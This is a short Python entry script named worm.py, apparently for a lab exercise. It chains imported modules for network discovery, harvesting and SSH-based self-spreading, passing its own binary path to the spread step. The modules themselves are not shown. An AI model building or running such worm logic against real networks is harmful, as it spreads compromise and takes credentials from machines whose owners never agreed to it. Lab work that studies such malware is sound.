#!/usr/bin/env python3
# worm.py — phase 1+2 entry
import sys
from pathlib import Path

from modules import discover, harvest, spread_ssh
import config


def main() -> int:
    print("[worm-py] phase 1+2")

    if discover.run(config.LAB_IFACE) is None:
        print("[worm-py] discovery failed", file=sys.stderr)
        return 1

    harvest.run()

    self_bin = str(Path("/proc/self/exe").resolve())
    spread_ssh.run(self_bin)
    return 0


if __name__ == "__main__":
    sys.exit(main())